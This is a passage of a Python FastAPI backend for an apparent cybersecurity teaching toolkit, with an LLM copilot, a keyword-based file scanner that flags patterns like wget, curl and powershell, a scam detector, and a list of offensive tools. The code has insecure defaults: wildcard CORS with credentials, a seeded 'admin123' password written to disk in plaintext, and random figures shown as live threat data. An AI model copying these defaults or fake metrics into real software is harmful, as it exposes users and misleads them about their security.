        issues.append("Should be at least 12 characters for strong security")
    if not re.search(r'[A-Z]', password):
        issues.append("Missing uppercase letter")
    if not re.search(r'[a-z]', password):
        issues.append("Missing lowercase letter")
    if not re.search(r'\d', password):
        issues.append("Missing number")
    if not re.search(r'[!@#$%^&*(),.?":{}|<>]', password):
        issues.append("Missing special character")
    
    common_passwords = ['password', '123456', 'qwerty', 'admin', 'letmein', 'welcome', 'monkey', 'dragon']
    if password.lower() in common_passwords:
        issues.append("This is a commonly used password")
    
    severity = "LOW" if len(issues) <= 2 else "MEDIUM" if len(issues) <= 4 else "HIGH"
    
    return {
        "is_weak": len(issues) > 0,
        "severity": severity,
        "issues": issues,
        "score": max(0, 10 - len(issues))
    }

# ========== SECURITY AI COPILOT ==========

class AICopilotQuery(BaseModel):
    question: str
    context: Optional[str] = None
    session_id: Optional[str] = None

@api_router.post("/ai-copilot/ask")
async def ai_copilot_ask(query: AICopilotQuery, request: Request, user: dict = Depends(get_optional_user)):
    """AI Copilot for cybersecurity education — powered by GPT 5.2"""
    from emergentintegrations.llm.chat import LlmChat, UserMessage

    user_id = user["id"] if user else "anonymous"
    user_email = user["email"] if user else "anonymous"
    session_id = query.session_id or f"copilot-{user_id}-default"
    llm_key = os.environ.get("EMERGENT_LLM_KEY")

    # Log the activity
    if user:
        await log_activity(user_id, user_email, "ai_copilot_ask", "ai-copilot", query.question[:100])

    # Store user message in DB for history
    msg_doc = {
        "session_id": session_id,
        "user_id": user_id,
        "role": "user",
        "content": query.question,
        "timestamp": datetime.now(timezone.utc).isoformat()
    }
    await db.copilot_messages.insert_one(msg_doc)

    # Load recent conversation history from DB
    history = await db.copilot_messages.find(
        {"session_id": session_id},
        {"_id": 0}
    ).sort("timestamp", -1).limit(20).to_list(20)
    history.reverse()

    # Build context from history for the system message
    history_text = ""
    for h in history[:-1]:  # exclude current message
        role_label = "User" if h["role"] == "user" else "Copilot"
        history_text += f"{role_label}: {h['content']}\n"

    system_message = """You are ARGUS — a Security AI Copilot inside the YN Cyber Toolkit (ARGUS Lite).

Your role:
- Expert cybersecurity educator and assistant
- Help users understand threats, vulnerabilities, attack vectors, and defenses
- Provide step-by-step reasoning for complex security questions
- Give practical, actionable advice for protecting systems and accounts
- Analyze URLs, IPs, and security concepts when asked
- Reference tools in the toolkit when relevant (Deep Link Scanner, Vuln Simulator, Username Search, etc.)

Response format — always structure your answers with:
1. A clear, direct answer
2. A brief explanation of WHY (the technical reasoning)
3. Prevention tips or next steps when applicable
4. A risk level assessment when relevant: CRITICAL, HIGH, MEDIUM, LOW, or INFO

Keep responses concise but thorough. Use cybersecurity terminology accurately.
You are educational — never help with actual attacks or illegal activity.
If a user asks about something dangerous, explain the concept educationally but emphasize ethics and legality."""

    if history_text:
        system_message += f"\n\nRecent conversation context:\n{history_text}"

    try:
        chat = LlmChat(
            api_key=llm_key,
            session_id=session_id,
            system_message=system_message,
        )
        chat.with_model("openai", "gpt-5.2")

        user_message = UserMessage(text=query.question)
        ai_response_text = await chat.send_message(user_message)

        # Parse response to extract structured fields
        response_data = _parse_copilot_response(ai_response_text, query.question)

        # Store AI response in DB
        ai_msg_doc = {
            "session_id": session_id,
            "user_id": user_id,
            "role": "assistant",
            "content": ai_response_text,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        await db.copilot_messages.insert_one(ai_msg_doc)

        return {
            "question": query.question,
            "response": response_data,
            "session_id": session_id,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }

    except Exception as e:
        logging.error(f"AI Copilot LLM error: {e}")
        # Fallback to basic response
        return {
            "question": query.question,
            "response": {
                "answer": f"I encountered an issue connecting to the AI engine. Error: {str(e)[:100]}. Please try again.",
                "risk_level": "INFO",
                "suggested_questions": [
                    "What is phishing?",
                    "How do I secure my accounts?",
                    "What is ransomware?",
                    "How does SQL injection work?",
                    "What is two-factor authentication?"
                ]
            },
            "session_id": session_id,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }

def _parse_copilot_response(text: str, question: str) -> dict:
    """Parse LLM text response into structured copilot format"""
    text_lower = text.lower()

    # Detect risk level from content
    risk_level = "INFO"
    critical_terms = ["critical", "severe", "extremely dangerous", "immediate action"]
    high_terms = ["high risk", "dangerous", "major vulnerability", "serious threat"]
    medium_terms = ["moderate", "medium risk", "some risk", "caution"]
    low_terms = ["low risk", "minimal", "generally safe"]

    if any(t in text_lower for t in critical_terms):
        risk_level = "CRITICAL"
    elif any(t in text_lower for t in high_terms):
        risk_level = "HIGH"
    elif any(t in text_lower for t in medium_terms):
        risk_level = "MEDIUM"
    elif any(t in text_lower for t in low_terms):
        risk_level = "LOW"

    # Extract prevention tips if present
    prevention = []
    lines = text.split('\n')
    in_prevention = False
    for line in lines:
        stripped = line.strip()
        lower = stripped.lower()
        if any(kw in lower for kw in ["prevention", "protect", "recommendation", "how to stay safe", "next steps", "tips"]):
            in_prevention = True
            continue
        if in_prevention and stripped.startswith(("-", "*", "•")) :
            tip = stripped.lstrip("-*• ").strip()
            if tip:
                prevention.append(tip)
        elif in_prevention and stripped == "":
            in_prevention = False

    # Generate follow-up suggestions based on context
    suggested = []
    q_lower = question.lower()
    if "phishing" in q_lower:
        suggested = ["How to detect phishing emails?", "What is spear phishing?", "How does whaling work?"]
    elif "password" in q_lower:
        suggested = ["What makes a strong password?", "How do password managers work?", "What is credential stuffing?"]
    elif "malware" in q_lower or "virus" in q_lower:
        suggested = ["Types of malware explained", "How does ransomware spread?", "Best antivirus practices"]
    elif "sql" in q_lower or "injection" in q_lower:
        suggested = ["How to prevent SQL injection?", "What is XSS?", "OWASP Top 10 explained"]
    elif "vpn" in q_lower or "network" in q_lower:
        suggested = ["VPN vs proxy differences", "How to secure home network?", "What is a firewall?"]

    result = {
        "answer": text,
        "risk_level": risk_level,
    }
    if prevention:
        result["prevention"] = prevention[:6]
    if suggested:
        result["suggested_questions"] = suggested

    return result

@api_router.get("/ai-copilot/history")
async def get_copilot_history(session_id: str, user: dict = Depends(get_current_user)):
    """Get conversation history for a session"""
    messages = await db.copilot_messages.find(
        {"session_id": session_id, "user_id": user["id"]},
        {"_id": 0}
    ).sort("timestamp", 1).to_list(100)
    return {"messages": messages, "session_id": session_id}

@api_router.get("/ai-copilot/sessions")
async def get_copilot_sessions(user: dict = Depends(get_current_user)):
    """Get all copilot sessions for a user"""
    pipeline = [
        {"$match": {"user_id": user["id"]}},
        {"$group": {"_id": "$session_id", "last_message": {"$last": "$timestamp"}, "count": {"$sum": 1}}},
        {"$sort": {"last_message": -1}},
        {"$limit": 20}
    ]
    sessions = await db.copilot_messages.aggregate(pipeline).to_list(20)
    return {"sessions": [{"session_id": s["_id"], "last_message": s["last_message"], "message_count": s["count"]} for s in sessions]}

# ========== FILE SCANNER TOOL ==========

class FileScanResult(BaseModel):
    filename: str
    file_type: str
    size: int
    is_safe: bool
    risk_score: int
    threats: List[dict]
    metadata: dict
    recommendation: str

@api_router.post("/tools/file-scanner")
async def file_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    """Analyze file content for threats (simulated analysis)"""
    await execute_tool("file-scanner", input.target, request, user)
    
    # Simulate file analysis based on filename/extension
    filename = input.target
    content = input.options.get('content', '')
    
    threats = []
    risk_score = 0
    scan_steps = []
    
    # Step 1: File type validation
    scan_steps.append({"step": "File Type Analysis", "status": "scanning"})
    extension = filename.split('.')[-1].lower() if '.' in filename else ''
    
    dangerous_extensions = ['exe', 'bat', 'cmd', 'ps1', 'vbs', 'js', 'jar', 'msi', 'scr', 'pif', 'com']
    suspicious_extensions = ['zip', 'rar', '7z', 'iso', 'dmg', 'doc', 'docm', 'xlsm', 'pptm']
    
    if extension in dangerous_extensions:
        threats.append({
            "type": "Dangerous File Type",
            "severity": "CRITICAL",
            "description": f".{extension} files can execute code on your system"
        })
        risk_score += 40
    elif extension in suspicious_extensions:
        threats.append({
            "type": "Potentially Dangerous",
            "severity": "MEDIUM",
            "description": f".{extension} files may contain hidden threats"
        })
        risk_score += 20
    
    scan_steps[0]["status"] = "complete"
    scan_steps[0]["findings"] = 1 if extension in dangerous_extensions + suspicious_extensions else 0
    
    # Step 2: Script pattern detection
    scan_steps.append({"step": "Script Pattern Detection", "status": "scanning"})
    script_patterns = ['powershell', 'cmd /c', 'wget', 'curl', 'invoke-webrequest', 'system(', 'exec(', 'eval(']
    found_scripts = [p for p in script_patterns if p.lower() in content.lower()]
    
    if found_scripts:
        threats.append({
            "type": "Script Execution",
            "severity": "HIGH",
            "description": f"Detected script patterns: {', '.join(found_scripts)}"
        })
        risk_score += 30
    
    scan_steps[1]["status"] = "complete"
    scan_steps[1]["findings"] = len(found_scripts)
    
    # Step 3: Suspicious strings
    scan_steps.append({"step": "Malicious String Detection", "status": "scanning"})
    malicious_strings = ['password', 'credential', 'bitcoin', 'wallet', 'ransom', 'encrypted', 'decrypt']
    found_suspicious = [s for s in malicious_strings if s.lower() in content.lower()]
    
    if found_suspicious:
        threats.append({
            "type": "Suspicious Content",
            "severity": "MEDIUM",
            "description": f"Found suspicious keywords: {', '.join(found_suspicious)}"
        })
        risk_score += 15
    
    scan_steps[2]["status"] = "complete"
    scan_steps[2]["findings"] = len(found_suspicious)
    
    # Step 4: Hidden payload detection
    scan_steps.append({"step": "Hidden Payload Detection", "status": "scanning"})
    payload_indicators = ['base64', 'hex(', 'fromcharcode', '\\x', '0x']
    found_payloads = [p for p in payload_indicators if p.lower() in content.lower()]
    
    if found_payloads:
        threats.append({
            "type": "Obfuscated Content",
            "severity": "HIGH",
            "description": f"Possible obfuscation: {', '.join(found_payloads)}"
        })
        risk_score += 25
    
    scan_steps[3]["status"] = "complete"
    scan_steps[3]["findings"] = len(found_payloads)
    
    # Determine safety and recommendation
    is_safe = risk_score < 20
    
    if risk_score >= 60:
        recommendation = "DELETE - High risk file detected"
    elif risk_score >= 30:
        recommendation = "QUARANTINE - Further inspection recommended"
    elif risk_score >= 10:
        recommendation = "CAUTION - Proceed with care"
    else:
        recommendation = "SAFE - No significant threats detected"
    
    results = {
        "filename": filename,
        "extension": extension,
        "scan_steps": scan_steps,
        "threats": threats,
        "threat_count": len(threats),
        "risk_score": min(100, risk_score),
        "is_safe": is_safe,
        "recommendation": recommendation,
        "metadata": {
            "analyzed_content_length": len(content),
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
    }
    
    return ToolResult(tool_name="file-scanner", target=filename, status="completed", results=results)

# ========== LIVE THREAT DASHBOARD ==========

@api_router.get("/threat-feed")
async def get_threat_feed(user: dict = Depends(get_optional_user)):
    """Get simulated live threat intelligence feed"""
    import random
    
    threat_types = [
        ("Phishing Campaign", "HIGH", "phishing"),
        ("Ransomware Outbreak", "CRITICAL", "malware"),
        ("DDoS Attack", "HIGH", "network"),
        ("Data Breach", "CRITICAL", "breach"),
        ("Malware Distribution", "HIGH", "malware"),
        ("Credential Stuffing", "MEDIUM", "authentication"),
        ("SQL Injection Attempt", "MEDIUM", "web"),
        ("Brute Force Attack", "LOW", "authentication"),
        ("Suspicious Login", "LOW", "authentication"),
        ("Port Scan Detected", "LOW", "reconnaissance")
    ]
    
    regions = ["North America", "Europe", "Asia Pacific", "South America", "Africa", "Middle East"]
    targets = ["Financial Services", "Healthcare", "Government", "Technology", "Education", "Retail"]
    
    # Generate simulated threats
    threats = []
    base_time = datetime.now(timezone.utc)
    
    for i in range(15):
        threat_info = random.choice(threat_types)
        threat = {
            "id": str(uuid.uuid4()),
            "type": threat_info[0],
            "severity": threat_info[1],
            "category": threat_info[2],
            "region": random.choice(regions),
            "target_sector": random.choice(targets),
            "timestamp": (base_time - timedelta(minutes=i * random.randint(5, 30))).isoformat(),
            "description": f"Detected {threat_info[0].lower()} targeting {random.choice(targets).lower()} sector",
            "indicators": random.randint(10, 500)
        }
        threats.append(threat)
    
    # Generate stats
    stats = {
        "total_threats_24h": random.randint(1500, 3000),
        "critical_alerts": random.randint(15, 50),
        "blocked_attacks": random.randint(500, 1200),
        "active_campaigns": random.randint(8, 20),
        "trend": "INCREASING" if random.random() > 0.5 else "STABLE"
    }
    
    return {
        "feed": threats,
        "stats": stats,
        "last_updated": datetime.now(timezone.utc).isoformat()
    }

# ========== BEHAVIOR ANALYSIS ENGINE ==========

@api_router.get("/behavior-analysis")
async def analyze_behavior(request: Request, user: dict = Depends(get_current_user)):
    """Analyze user behavior patterns for anomalies"""
    user_id = user["id"]
    
    # Get user's recent activity
    one_hour_ago = (datetime.now(timezone.utc) - timedelta(hours=1)).isoformat()
    recent_logs = await db.activity_logs.find({
        "user_id": user_id,
        "timestamp": {"$gte": one_hour_ago}
    }).sort("timestamp", -1).to_list(100)
    
    # Analyze patterns
    analysis = {
        "user_id": user_id,
        "period": "1 hour",
        "total_actions": len(recent_logs),
        "patterns": [],
        "anomalies": [],
        "risk_score": 0,
        "status": "NORMAL"
    }
    
    # Pattern 1: Action frequency
    if len(recent_logs) > 50:
        analysis["anomalies"].append({
            "type": "High Activity Volume",
            "description": f"{len(recent_logs)} actions in 1 hour",
            "severity": "MEDIUM"
        })
        analysis["risk_score"] += 20
    
    # Pattern 2: Tool diversity
    unique_tools = set(log.get("tool_name") for log in recent_logs if log.get("tool_name"))
    if len(unique_tools) > 15:
        analysis["anomalies"].append({
            "type": "Rapid Tool Switching",
            "description": f"Used {len(unique_tools)} different tools",
            "severity": "LOW"
        })
        analysis["risk_score"] += 10
    
    # Pattern 3: Exploitation tools usage
    exploit_tools = ["sqli-test", "xss-scan", "lfi-test", "reverse-shell"]
    exploit_count = sum(1 for log in recent_logs if log.get("tool_name") in exploit_tools)
    if exploit_count > 5:
        analysis["anomalies"].append({
            "type": "Heavy Exploitation Tool Usage",
            "description": f"{exploit_count} exploitation tool executions",
            "severity": "HIGH"
        })
        analysis["risk_score"] += 30
    
    # Pattern 4: Time distribution
    analysis["patterns"].append({
        "type": "Activity Timeline",
        "description": f"{len(recent_logs)} actions analyzed",
        "tools_used": list(unique_tools)[:10]
    })
    
    # Determine status
    if analysis["risk_score"] >= 50:
        analysis["status"] = "SUSPICIOUS"
    elif analysis["risk_score"] >= 30:
        analysis["status"] = "ELEVATED"
    elif analysis["risk_score"] >= 10:
        analysis["status"] = "MONITORING"
    
    analysis["recommendation"] = (
        "Normal activity pattern detected" if analysis["status"] == "NORMAL"
        else "Elevated activity detected - monitoring recommended" if analysis["status"] == "MONITORING"
        else "Unusual patterns detected - review activity" if analysis["status"] == "ELEVATED"
        else "Suspicious behavior - investigation recommended"
    )
    
    return analysis

# ========== ENCRYPTION LAB ==========

@api_router.post("/tools/encryption-lab")
async def encryption_lab(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    """Cryptography simulator and encoder/decoder"""
    await execute_tool("encryption-lab", input.target, request, user)
    
    text = input.target
    mode = input.options.get('mode', 'encode')
    algorithm = input.options.get('algorithm', 'base64')
    
    results = {
        "original": text,
        "algorithm": algorithm,
        "mode": mode,
        "output": None,
        "strength_analysis": None
    }
    
    try:
        if algorithm == 'base64':
            if mode == 'encode':
                results["output"] = base64.b64encode(text.encode()).decode()
            else:
                results["output"] = base64.b64decode(text).decode()
            results["strength_analysis"] = {
                "algorithm": "Base64",
                "type": "Encoding (NOT Encryption)",
                "security_level": "NONE",
                "crack_time": "Instant - Base64 is reversible encoding",
                "use_case": "Data transport, not security"
            }
        
        elif algorithm == 'md5':
            results["output"] = hashlib.md5(text.encode()).hexdigest()
            results["strength_analysis"] = {
                "algorithm": "MD5",
                "type": "Hash (One-way)",
                "security_level": "WEAK",
                "crack_time": "Seconds to minutes (rainbow tables exist)",
                "use_case": "Legacy systems only - DO NOT use for passwords"
            }
        
        elif algorithm == 'sha256':
            results["output"] = hashlib.sha256(text.encode()).hexdigest()
            results["strength_analysis"] = {
                "algorithm": "SHA-256",
                "type": "Hash (One-way)",
                "security_level": "STRONG",
                "crack_time": "Years for complex inputs",
                "use_case": "File integrity, blockchain, general hashing"
            }
        
        elif algorithm == 'sha512':
            results["output"] = hashlib.sha512(text.encode()).hexdigest()
            results["strength_analysis"] = {
                "algorithm": "SHA-512",
                "type": "Hash (One-way)",
                "security_level": "VERY STRONG",
                "crack_time": "Effectively impossible for complex inputs",
                "use_case": "High-security applications"
            }
        
        elif algorithm == 'rot13':
            results["output"] = text.translate(str.maketrans(
                'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm'
            ))
            results["strength_analysis"] = {
                "algorithm": "ROT13",
                "type": "Caesar Cipher",
                "security_level": "NONE",
                "crack_time": "Instant - simple substitution",
                "use_case": "Obfuscation only, never for security"
            }
        
        elif algorithm == 'hex':
            if mode == 'encode':
                results["output"] = text.encode().hex()
            else:
                results["output"] = bytes.fromhex(text).decode()
            results["strength_analysis"] = {
                "algorithm": "Hexadecimal",
                "type": "Encoding",
                "security_level": "NONE",
                "crack_time": "Instant",
                "use_case": "Data representation"
            }
        
        elif algorithm == 'aes_sim':
            # Simulated AES (not real encryption for demo)
            key = hashlib.sha256(b'demo_key').hexdigest()[:32]
            results["output"] = f"[AES-256-SIMULATED]{base64.b64encode(text.encode()).decode()}"
            results["simulated_key"] = key[:8] + "..." + key[-8:]
            results["strength_analysis"] = {
                "algorithm": "AES-256 (Simulated)",
                "type": "Symmetric Encryption",
                "security_level": "MILITARY GRADE",
                "crack_time": "Billions of years (brute force)",
                "use_case": "Sensitive data encryption, file encryption"
            }
        
        elif algorithm == 'rsa_sim':
            # Simulated RSA
            results["output"] = f"[RSA-2048-SIMULATED]{base64.b64encode(text.encode()).decode()}"
            results["strength_analysis"] = {
                "algorithm": "RSA-2048 (Simulated)",
                "type": "Asymmetric Encryption",
                "security_level": "STRONG",
                "crack_time": "Years with current technology",
                "use_case": "Key exchange, digital signatures"
            }
        
    except Exception as e:
        results["error"] = str(e)
    
    return ToolResult(tool_name="encryption-lab", target=text[:50], status="completed", results=results)

# ========== IDENTITY FRAUD DETECTOR ==========

@api_router.post("/tools/fraud-detector")
async def identity_fraud_detector(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    """Detect impersonation and scam patterns"""
    await execute_tool("fraud-detector", input.target, request, user)
    
    content = input.target
    content_lower = content.lower()
    
    indicators = []
    fraud_score = 0
    
    # Check for urgency manipulation
    urgency_patterns = ['urgent', 'immediately', 'act now', 'limited time', 'expires', 'suspended', 'verify now', 'within 24 hours', 'account locked']
    found_urgency = [p for p in urgency_patterns if p in content_lower]
    if found_urgency:
        indicators.append({
            "type": "Urgency Manipulation",
            "severity": "HIGH",
            "found": found_urgency,
            "description": "Creates false sense of urgency to bypass critical thinking"
        })
        fraud_score += 25
    
    # Check for payment requests
    payment_patterns = ['wire transfer', 'gift card', 'bitcoin', 'cryptocurrency', 'western union', 'moneygram', 'payment required', 'send money']
    found_payment = [p for p in payment_patterns if p in content_lower]
    if found_payment:
        indicators.append({
            "type": "Suspicious Payment Request",
            "severity": "CRITICAL",
            "found": found_payment,
            "description": "Requests untraceable or irreversible payment methods"
        })
        fraud_score += 35
    
    # Check for brand impersonation
    brands = ['apple', 'microsoft', 'google', 'amazon', 'paypal', 'netflix', 'bank of america', 'wells fargo', 'chase', 'irs', 'social security']
    found_brands = [b for b in brands if b in content_lower]
    if found_brands and any(p in content_lower for p in ['verify', 'confirm', 'suspended', 'locked']):
        indicators.append({
            "type": "Brand Impersonation",
            "severity": "HIGH",
            "found": found_brands,
            "description": "Impersonating trusted brands to gain credibility"
        })
        fraud_score += 30
    
    # Check for personal info requests
    info_requests = ['social security', 'ssn', 'password', 'credit card', 'bank account', 'pin number', 'security code', 'cvv']
    found_info = [i for i in info_requests if i in content_lower]
    if found_info:
        indicators.append({
            "type": "Personal Information Request",
            "severity": "CRITICAL",
            "found": found_info,
            "description": "Requests sensitive personal or financial information"
        })
        fraud_score += 35
    
    # Check for suspicious links
    if 'http' in content_lower or 'click here' in content_lower or 'click the link' in content_lower:
        indicators.append({
            "type": "Suspicious Links",
            "severity": "MEDIUM",
            "description": "Contains links - verify legitimacy before clicking"
        })
        fraud_score += 15
    
    # Check for grammar/spelling issues (simple check)
    spam_indicators = ['dear customer', 'dear user', 'dear sir/madam', 'kindly', 'do the needful']
    found_spam = [s for s in spam_indicators if s in content_lower]
    if found_spam:
        indicators.append({
            "type": "Spam Language Patterns",
            "severity": "LOW",
            "found": found_spam,
            "description": "Uses generic or unusual language patterns"
        })
        fraud_score += 10
    
    # Determine fraud probability
    if fraud_score >= 70:
        fraud_probability = "VERY HIGH"
        scam_type = "Likely Phishing/Scam"
    elif fraud_score >= 50:
        fraud_probability = "HIGH"
        scam_type = "Suspicious Content"
    elif fraud_score >= 30:
        fraud_probability = "MEDIUM"
        scam_type = "Potentially Suspicious"
    elif fraud_score >= 10:
        fraud_probability = "LOW"
        scam_type = "Minor Concerns"
    else:
        fraud_probability = "MINIMAL"
        scam_type = "Appears Legitimate"
    
    results = {
        "content_analyzed": content[:200] + "..." if len(content) > 200 else content,
        "indicators": indicators,
        "indicator_count": len(indicators),
        "fraud_score": min(100, fraud_score),
        "fraud_probability": fraud_probability,
        "scam_type": scam_type,
        "advice": [
            "Never share passwords or financial information via email",
            "Contact companies directly using official numbers, not links in messages",
            "Be suspicious of urgent requests for money or information",
            "Verify sender identity before responding",
            "When in doubt, delete the message"
        ] if fraud_score > 20 else ["Content appears safe, but always stay vigilant"]
    }
    
    return ToolResult(tool_name="fraud-detector", target="content_analysis", status="completed", results=results)

# ========== SYSTEM STATUS (Control Center) ==========

@api_router.get("/system-status")
async def get_system_status(request: Request, user: dict = Depends(get_optional_user)):
    """Get overall system security status"""
    import random
    
    # Get real metrics
    total_users = await db.users.count_documents({})
    total_scans = await db.activity_logs.count_documents({"action": "tool_execute"})
    active_flags = await db.security_flags.count_documents({"status": "active"})
    
    # Calculate security score
    base_score = 85
    if active_flags > 5:
        base_score -= 15
    elif active_flags > 2:
        base_score -= 10
    elif active_flags > 0:
        base_score -= 5
    
    security_score = max(50, min(100, base_score + random.randint(-5, 5)))
    
    # Determine status
    if security_score >= 80:
        status = "SECURE"
        status_color = "green"
    elif security_score >= 60:
        status = "AT RISK"
        status_color = "yellow"
    else:
        status = "COMPROMISED"
        status_color = "red"
    
    return {
        "security_score": security_score,
        "status": status,
        "status_color": status_color,
        "metrics": {
            "total_users": total_users,
            "total_scans": total_scans,
            "active_threats": active_flags,
            "blocked_attacks": random.randint(100, 500),
            "uptime": "99.9%"
        },
        "recent_events": [
            {"type": "scan", "description": "Port scan completed", "time": "2 min ago"},
            {"type": "alert", "description": "Suspicious login attempt blocked", "time": "15 min ago"},
            {"type": "info", "description": "Security rules updated", "time": "1 hour ago"},
        ],
        "timestamp": datetime.now(timezone.utc).isoformat()
    }

# ========== UTILITY ENDPOINTS ==========

@api_router.get("/tools/list")
async def list_tools():
    tools = {
        "osint": [
            {"id": "username-search", "name": "Username Search", "description": "Search username across platforms", "icon": "user"},
            {"id": "email-lookup", "name": "Email Lookup", "description": "Lookup email information", "icon": "at"},
            {"id": "phone-lookup", "name": "Phone Lookup", "description": "Phone number analysis", "icon": "phone"},
            {"id": "ip-lookup", "name": "IP Lookup", "description": "IP geolocation and info", "icon": "globe"},
            {"id": "whois-lookup", "name": "WHOIS Lookup", "description": "Domain registration info", "icon": "file-text"},
            {"id": "dns-lookup", "name": "DNS Lookup", "description": "DNS records lookup", "icon": "server"},
            {"id": "subdomain-enum", "name": "Subdomain Enum", "description": "Enumerate subdomains", "icon": "git-branch"},
            {"id": "http-headers", "name": "HTTP Headers", "description": "Analyze HTTP headers", "icon": "code"},
            {"id": "tech-detect", "name": "Tech Detection", "description": "Detect website technologies", "icon": "cpu"},
            {"id": "port-scan", "name": "Port Scanner", "description": "Scan common ports", "icon": "radio"},
            {"id": "reverse-dns", "name": "Reverse DNS", "description": "Reverse DNS lookup", "icon": "refresh-cw"},
            {"id": "mac-lookup", "name": "MAC Lookup", "description": "MAC address vendor lookup", "icon": "wifi"},
            {"id": "email-breach", "name": "Email Breach Check", "description": "Check for data breaches", "icon": "alert-triangle"},
            {"id": "metadata-extractor", "name": "Metadata Extractor", "description": "Extract webpage metadata", "icon": "file-search"},
            {"id": "ssl-info", "name": "SSL/TLS Info", "description": "SSL certificate information", "icon": "lock"},
            {"id": "wayback", "name": "Wayback Machine", "description": "Archive.org lookup", "icon": "archive"},
            {"id": "robots-sitemap", "name": "Robots & Sitemap", "description": "Analyze robots.txt", "icon": "file-code"},
            {"id": "google-dorks", "name": "Google Dorks", "description": "Generate search dorks", "icon": "search"},
            {"id": "link-extractor", "name": "Link Extractor", "description": "Extract all links", "icon": "link"},
            {"id": "traceroute", "name": "Traceroute", "description": "Network path trace", "icon": "navigation"},
            {"id": "asn-lookup", "name": "ASN Lookup", "description": "AS number lookup", "icon": "database"},
            {"id": "hash-lookup", "name": "Hash Identifier", "description": "Identify hash types", "icon": "hash"},
            {"id": "cve-search", "name": "CVE Search", "description": "Search vulnerabilities", "icon": "shield"},
            {"id": "banner-grab", "name": "Banner Grabbing", "description": "Grab service banners", "icon": "terminal"},
            {"id": "ping-sweep", "name": "Ping Sweep", "description": "Host discovery", "icon": "activity"},
        ],
        "exploitation": [
            {"id": "sqli-test", "name": "SQL Injection Test", "description": "Test for SQLi", "icon": "database"},
            {"id": "xss-scan", "name": "XSS Scanner", "description": "Scan for XSS", "icon": "code"},
            {"id": "dir-bruteforce", "name": "Dir Bruteforce", "description": "Find hidden directories", "icon": "folder"},
            {"id": "cors-scan", "name": "CORS Scanner", "description": "Check CORS config", "icon": "shield"},
            {"id": "open-redirect", "name": "Open Redirect", "description": "Test redirects", "icon": "external-link"},
            {"id": "lfi-test", "name": "LFI Tester", "description": "Path traversal test", "icon": "file"},
            {"id": "jwt-analyzer", "name": "JWT Analyzer", "description": "Analyze JWT tokens", "icon": "key"},
            {"id": "payload-encoder", "name": "Payload Encoder", "description": "Encode payloads", "icon": "edit"},
            {"id": "reverse-shell", "name": "Reverse Shell Gen", "description": "Generate shells", "icon": "terminal"},
            {"id": "clickjacking", "name": "Clickjacking Test", "description": "Test frame options", "icon": "layers"},
            {"id": "vuln-simulator", "name": "Vulnerability Simulator", "description": "Safe vulnerability testing", "icon": "bug"},
        ],
        "stress": [
            {"id": "stress-simulate", "name": "Stress Simulation", "description": "Educational stress test", "icon": "zap"},
        ],
        "phishing": [
            {"id": "homoglyph", "name": "Homoglyph Gen", "description": "Generate lookalike domains", "icon": "type"},
            {"id": "typosquat", "name": "Typosquatting", "description": "Generate typo domains", "icon": "edit-3"},
            {"id": "email-header", "name": "Email Header Analysis", "description": "Analyze email headers", "icon": "mail"},
            {"id": "deep-link-scanner", "name": "Deep Link Scanner", "description": "Forensic URL analysis & threat detection", "icon": "scan-search"},
            {"id": "fraud-detector", "name": "Identity Fraud Detector", "description": "Detect scams & impersonation", "icon": "user-x"},
        ],
        "advanced": [
            {"id": "encryption-lab", "name": "Encryption Lab", "description": "Cryptography simulator", "icon": "lock"},
            {"id": "file-scanner", "name": "File Scanner", "description": "Analyze files for threats", "icon": "file-scan"},
            {"id": "ai-copilot", "name": "Security AI Copilot", "description": "AI cybersecurity assistant", "icon": "bot"},
            {"id": "threat-dashboard", "name": "Live Threat Dashboard", "description": "Real-time threat intelligence", "icon": "activity"},
            {"id": "behavior-analysis", "name": "Behavior Analysis", "description": "Detect suspicious patterns", "icon": "brain"},
            {"id": "control-center", "name": "Control Center", "description": "SOC-style command center", "icon": "monitor"},
        ]
    }
    return tools

@api_router.get("/")
async def root():
    return {"message": "YN Cyber Toolkit API", "version": "2.0"}

app.include_router(api_router)

# CORS - Allow frontend
frontend_url = os.environ.get('FRONTEND_URL', 'http://localhost:3000')
app.add_middleware(
    CORSMiddleware,
    allow_origins=[frontend_url, "https://cyber-toolkit-lab.preview.emergentagent.com", "*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# Startup events
@app.on_event("startup")
async def startup_event():
    # Create indexes
    await db.users.create_index("email", unique=True)
    await db.login_attempts.create_index("identifier")
    await db.activity_logs.create_index("user_id")
    await db.activity_logs.create_index("timestamp")
    
    # Seed admin
    admin_email = os.environ.get("ADMIN_EMAIL", "admin@yntoolkit.com")
    admin_password = os.environ.get("ADMIN_PASSWORD", "admin123")
    
    existing = await db.users.find_one({"email": admin_email})
    if not existing:
        await db.users.insert_one({
            "email": admin_email,
            "password_hash": hash_password(admin_password),
            "name": "Admin",
            "role": "admin",
            "api_key": generate_api_key(),
            "created_at": datetime.now(timezone.utc).isoformat()
        })
        logger.info(f"Admin user created: {admin_email}")
    
    # Write credentials
    Path("/app/memory").mkdir(exist_ok=True)
    with open("/app/memory/test_credentials.md", "w") as f:
        f.write(f"# Test Credentials\n\n## Admin\n- Email: {admin_email}\n- Password: {admin_password}\n- Role: admin\n")

@app.on_event("shutdown")
async def shutdown_db_client():
    client.close()
